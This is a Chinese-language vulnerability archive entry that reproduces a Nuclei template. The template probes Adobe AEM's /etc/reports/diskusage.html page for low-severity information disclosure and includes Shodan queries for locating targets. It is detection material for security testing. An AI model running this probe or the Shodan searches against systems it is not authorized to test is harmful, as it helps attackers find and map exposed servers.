---
title: 'aem-disk-usage: Adobe AEM Disk Usage Information Disclosure'
cve: ''
severity: 低危
type: ''
vendor: adobe
product: Adobe AEM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-disk-usage.yaml
biupoc_url: https://poc.biu.life/ti/vFmkW-i003TU3XHDfcTjIhzCwAE2eBBtSbkR-mRUx4tzVsIbgns7rETqhTyybt93vITuRfCbvllACby_Ln_CJ80nQrJFP63cMr3GD_I
references:
- https://s4e.io/tools/adobe-aem-disk-usage-information-exposure-scanner
- https://github.com/six2dez/pentest-book/blob/master/enumeration/webservices/adobe-aem.md
- https://experienceleague.adobe.com/en/docs/experience-manager-65/content/sites/administering/operations/reporting
- https://experienceleague.adobe.com/en/docs/experience-cloud-kcs/kbarticles/ka-17496
- https://4thoughtmarketing.com/wp-content/uploads/2023/07/Detectify_Coverage_July_2018.pdf
- https://experienceleague.adobe.com/en/docs/experience-manager-cloud-service/content/assets/admin/asset-reports
---

# aem-disk-usage: Adobe AEM Disk Usage Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vFmkW-i003TU3XHDfcTjIhzCwAE2eBBtSbkR-mRUx4tzVsIbgns7rETqhTyybt93vITuRfCbvllACby_Ln_CJ80nQrJFP63cMr3GD_I) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Adobe AEM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Adobe AEM Disk Usage Information is exposed.

## PoC

```yaml
id: aem-disk-usage

info:
  name: Adobe AEM Disk Usage Information Disclosure
  author: dhiyaneshDk
  severity: low
  description: Adobe AEM Disk Usage Information is exposed.
  reference:
    - https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/aem2.txt
  classification:
    cpe: cpe:2.3:a:adobe:acs_aem_commons:*:*:*:*:*:*:*:*
  metadata:
    max-request: 2
    vendor: adobe
    product: acs_aem_commons
    shodan-query:
      - http.title:"AEM Sign In"
      - http.component:"Adobe Experience Manager"
  tags: misconfig,aem,adobe,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/etc/reports/diskusage.html"
      - "{{BaseURL}}/etc/reports/diskusage.html?path=/content/dam"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        words:
          - 'Disk Usage /'
          - '<th>nodes</th>'
        condition: and

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a004730450221009cb845c7fdc1d95385ba405f87769cbf1cb0aecdfe95710198fe9098666deb42022076fc88981d19843c13c4eff7563acb290d379b87828e40ca5678cc2171b9e69d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aem-disk-usage-adobe-aem-disk-usage-information-disclosure.yaml`](../../pocs/2025/2025_aem-disk-usage-adobe-aem-disk-usage-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-disk-usage.yaml
- https://s4e.io/tools/adobe-aem-disk-usage-information-exposure-scanner
- https://github.com/six2dez/pentest-book/blob/master/enumeration/webservices/adobe-aem.md
- https://experienceleague.adobe.com/en/docs/experience-manager-65/content/sites/administering/operations/reporting
- https://experienceleague.adobe.com/en/docs/experience-cloud-kcs/kbarticles/ka-17496
- https://4thoughtmarketing.com/wp-content/uploads/2023/07/Detectify_Coverage_July_2018.pdf
- https://experienceleague.adobe.com/en/docs/experience-manager-cloud-service/content/assets/admin/asset-reports
